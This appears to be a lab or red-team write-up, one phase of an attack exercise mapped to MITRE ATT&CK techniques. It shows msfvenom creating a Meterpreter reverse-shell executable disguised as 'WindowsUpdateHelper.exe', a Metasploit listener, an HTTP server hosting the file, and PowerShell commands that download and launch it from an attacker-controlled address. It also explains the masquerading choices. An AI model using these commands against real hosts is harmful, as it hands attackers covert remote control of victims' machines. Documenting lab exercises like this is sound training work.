# Phase 4: Payload Creation & Delivery

## Objective
Generate a backdoor payload disguised as a legitimate update utility, and deliver it to the compromised host for execution.

## Techniques
**Develop Capabilities: Malware** — [T1587.001](https://attack.mitre.org/techniques/T1587/001/)\
**Ingress Tool Transfer** — [T1105](https://attack.mitre.org/techniques/T1105/)\
**Tactics:** Resource Development, Command and Control

## What I Did

### 1. Generated the payload
Using `msfvenom`, I created a Windows executable payload and named it `WindowsUpdateHelper.exe` to disguise it as a legitimate Windows update component:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.56.11 LPORT=4444 -f exe -o WindowsUpdateHelper.exe
```

<img width="1907" height="318" alt="Screenshot 2026-12-04 111749" src="https://github.com/user-attachments/assets/22b37532-b422-489e-8f43-8496ea1ab6fa" />


### 2. Started a Metasploit listener
To catch the reverse connection once the payload executed:

```
msfconsole
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.56.11
set LPORT 4444
run
```
<img width="1574" height="65" alt="Screenshot 2026-12-24 161157" src="https://github.com/user-attachments/assets/ec150309-62ed-4dfb-ac00-9e25051c0ef2" />


### 3. Delivered the payload
I hosted the payload on a simple Python web server from the attacker machine:

```bash
python3 -m http.server 8080
```

<img width="1312" height="801" alt="Screenshot 2026-11-24 144822" src="https://github.com/user-attachments/assets/35b79ee8-71fd-43bf-8fc2-a7abca20bb25" />



Then via powershell on the windows host, I ran the following commands to download and run the payload:

```powershell
Invoke-WebRequest -Uri "http://192.168.56.11:8080/WindowsUpdateHelper.exe" -OutFile "C:\Users\Public\WindowsUpdateHelper.exe"
Start-Process "C:\Users\Public\WindowsUpdateHelper.exe"
```

<img width="1015" height="806" alt="Screenshot 2026-11-24 144739" src="https://github.com/user-attachments/assets/20a06e55-829e-406b-b755-b0d01675f3ae" />

### 4. Session established
Running the payload triggered a callback to the Metasploit listener, opening a Meterpreter session on the compromised host:

```
meterpreter >
```

## Result
A disguised backdoor executable was delivered to `C:\Users\Public\WindowsUpdateHelper.exe` and executed, giving an interactive Meterpreter session on `192.168.56.20` with the privileges of the account that ran it.

<img width="1915" height="300" alt="Screenshot 2026-12-24 162004" src="https://github.com/user-attachments/assets/f21b700b-e16e-4509-b23f-cd3588e45b4e" />

## Notes
- `C:\Users\Public` was chosen as the drop location because it's writable by any local user and commonly overlooked in casual reviews of user directories, since it's not tied to a specific profile.
- Naming the file `WindowsUpdateHelper.exe` is a form of masquerading intended to avoid suspicion if a user or admin happens to glance at the file listing or Task Manager.
- Hosting the payload over plain HTTP on port 8080 is simple but noisy — the transfer is visible in network logs and the file has no code signing.
